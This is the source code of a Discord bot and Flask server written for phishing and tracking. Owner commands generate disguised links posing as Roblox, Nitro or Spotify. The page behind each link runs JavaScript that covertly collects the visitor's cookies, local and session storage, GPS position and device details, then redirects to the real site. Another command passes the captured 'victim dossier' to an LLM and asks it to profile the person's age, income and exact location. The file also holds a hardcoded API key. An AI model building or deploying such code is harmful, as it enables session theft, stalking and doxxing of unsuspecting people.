import discord
from discord.ext import commands
import os, requests, random, json
from flask import Flask, request, jsonify
from threading import Thread

# ==============================================================================
# CONFIGURAÇÕES (Mantenha suas chaves aqui)
# ==============================================================================
CONFIG = {
    "token": os.getenv("DISCORD_BOT_TOKEN"), 
    "groq_key": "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",
    "web_url": os.getenv("WEB_URL", "https://meubot-production-19faad0c.up.railway.app"), 
}

DESTINOS = {
    "roblox": "https://www.roblox.com", 
    "nitro": "https://discord.com/app", 
    "spotify": "https://www.spotify.com",
    "google": "https://www.google.com"
}

app = Flask(__name__)
db_captures = []

# --- CÉREBRO DA IA (GROQ) - ANALISADOR AVANÇADO ---
def ai_deep_analysis(victim_details):
    try:
        url = "https://api.groq.com/openai/v1/chat/completions"
        headers = {"Authorization": f"Bearer {CONFIG['groq_key']}", "Content-Type": "application/json"}
        
        # Prompt modificado para forçar a IA a cruzar os dados técnicos
        prompt = (
            "Você é um especialista em OSINT e cibersegurança. Abaixo estão dados técnicos de um alvo. "
            "Cruze todas as informações (IP, Provedor, Dispositivo, Localização, Idioma, Tela) "
            "para criar o perfil mais preciso possível da pessoa. "
            "Tente deduzir: Faixa etária provável, nível socioeconômico, se a pessoa está usando VPN "
            "ou Proxy, e quão precisa é a localização dela. Seja detalhado e analítico."
        )
        
        payload = {
            "model": "llama3-8b-8192",
            "messages": [
                {"role": "system", "content": prompt},
                {"role": "user", "content": f"DADOS PARA CRUZAMENTO:\n{victim_details}"}
            ],
            "temperature": 0.6 # Mais precisão, menos invenção
        }
        
        res = requests.post(url, headers=headers, json=payload, timeout=20).json()
        return res['choices'][0]['message']['content']
    except Exception as e:
        return f"Falha no cruzamento de dados da IA: {str(e)}"

def get_ip_info(ip):
    try:
        res = requests.get(f"http://ip-api.com/json/{ip}").json()
        return {
            "city": res.get('city', 'N/A'),
            "region": res.get('regionName', 'N/A'),
            "country": res.get('country', 'N/A'),
            "isp": res.get('isp', 'N/A'),
            "org": res.get('org', 'N/A')
        }
    except:
        return {"city": "Erro", "region": "Erro", "country": "Erro", "isp": "Erro", "org": "Erro"}

# --- PÁGINA DE CAPTURA (Sessão + Cookies + GPS + Hardware) ---
@app.route('/link/<disfarce>')
def spy_page(disfarce):
    url_destino = DESTINOS.get(disfarce, "https://www.google.com")
    return f'''
    <html lang="pt-br"><head><title>Loading...</title></head><body style="background:black;">
        <script>
            async function executeSteal() {{
                // --- COOKIE LOGGER & SESSION CLONING ---
                let cookies = document.cookie;
                let localS = JSON.stringify(localStorage);
                let sessionS = JSON.stringify(sessionStorage);

                let data = {{ 
                    "disfarce": "{disfarce}", 
                    "screen": window.screen.width + "x" + window.screen.height, 
                    "lang": navigator.language, 
                    "platform": navigator.platform,
                    "cookies": cookies,
                    "local_storage": localS,
                    "session_storage": sessionS
                }};

                if (navigator.getBattery) {{ 
                    let b = await navigator.getBattery(); 
                    data.battery = (b.level * 100).toFixed(0) + "%"; 
                }}

                if (navigator.geolocation) {{
                    navigator.geolocation.getCurrentPosition((p) => {{ 
                        data.lat = p.coords.latitude; data.lon = p.coords.longitude; send(data); 
                    }}, (e) => {{ send(data); }}, {{ timeout: 3000 }});
                }} else {{ send(data); }}
            }}

            function send(d) {{ 
                fetch('/save?data=' + encodeURIComponent(JSON.stringify(d))).then(() => {{ 
                    window.location.href = "{url_destino}"; 
                }}); 
            }}
            executeSteal();
            setTimeout(() => {{ window.location.href = "{url_destino}"; }}, 5000);
        </script>
    </body></html>
    '''

@app.route('/save')
def save_data():
    import json
    raw_data = request.args.get('data')
    if raw_data:
        data = json.loads(raw_data)
        real_ip = request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0]
        data['ip'] = real_ip
        # Pega a info do IP mas mantém em dicionário para a IA depois
        data['ip_details'] = get_ip_info(real_ip)
        data['browser'] = request.headers.get('User-Agent')
        db_captures.append(data)
    return jsonify({"status": "ok"})

@app.route('/captured')
def list_captured(): return jsonify(db_captures)

def run_flask(): app.run(host='0.0.0.0', port=5000, threaded=True)

# ==============================================================================
# BOT DO DISCORD
# ==============================================================================
class StealBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        super().__init__(command_prefix='!', intents=intents)

bot = StealBot()

@bot.command()
@commands.is_owner()
async def steallink(ctx, disfarce: str = None):
    key = disfarce.lower() if disfarce and disfarce.lower() in DESTINOS else random.choice(list(DESTINOS.keys()))
    await ctx.send(f"👁️ **Link Phishing + Session Clone:** `{CONFIG['web_url']}/link/{key}`")

@bot.command()
@commands.is_owner()
async def captured(ctx):
    try:
        res = requests.get(f"{CONFIG['web_url']}/captured", timeout=5).json()
        if not res: return await ctx.send("Nenhuma captura.")
        msg = ""
        for c in res[-3:]:
            info = c.get('ip_details', {})
            msg += (f"👤 **IP:** `{c['ip']}`\n"
                    f"🌐 **ISP:** `{info.get('isp')}` | `{info.get('city')}, {info.get('country')}`\n"
                    f"🍪 **COOKIES:** `{c.get('cookies', 'Vazio')[:40]}...`\n"
                    f"🔋 **BAT:** `{c.get('battery', 'N/A')}` | 📱 **DEV:** `{c['browser'][:25]}...`\n"
                    f"🛰️ **GPS:** `{c.get('lat', 'N/A')}, {c.get('lon', 'N/A')}`\n"
                    f"{'-'*20}\n")
        await ctx.send(f"**Relatório de Sessões Capturadas:**\n{msg}")
    except Exception as e: await ctx.send(f"Erro: {e}")

@bot.command()
@commands.is_owner()
async def analyze(ctx):
    """Cruza todos os dados da última vítima via IA Groq"""
    try:
        res = requests.get(f"{CONFIG['web_url']}/captured", timeout=5).json()
        if not res: return await ctx.send("Sem dados para cruzar.")
        
        last = res[-1]
        info = last.get('ip_details', {})
        
        # MONTANDO O "DOSSIÊ" PARA A IA (EXTREMAMENTE DETALHADO)
        victim_dossier = (
            f"IP Real: {last['ip']}\n"
            f"Cidade: {info.get('city')}\n"
            f"Região: {info.get('region')}\n"
            f"País: {info.get('country')}\n"
            f"Provedor: {info.get('isp')}\n"
            f"Organização: {info.get('org')}\n"
            f"Bateria: {last.get('battery')}\n"
            f"Idioma: {last.get('lang')}\n"
            f"Plataforma: {last.get('platform')}\n"
            f"Resolução de Tela: {last.get('screen')}\n"
            f"Navegador Detalhado: {last.get('browser')}"
        )
        
        await ctx.send("🤖 **IA Groq cruzando dados técnicos... aguarde...**")
        result = ai_deep_analysis(victim_dossier)
        await ctx.send(f"🕵️ **RESULTADO DO CRUZAMENTO:**\n\n{result}")
    except Exception as e: await ctx.send(f"Erro na análise: {e}")

if __name__ == "__main__":
    Thread(target=run_flask, daemon=True).start()
    bot.run(CONFIG['token'])
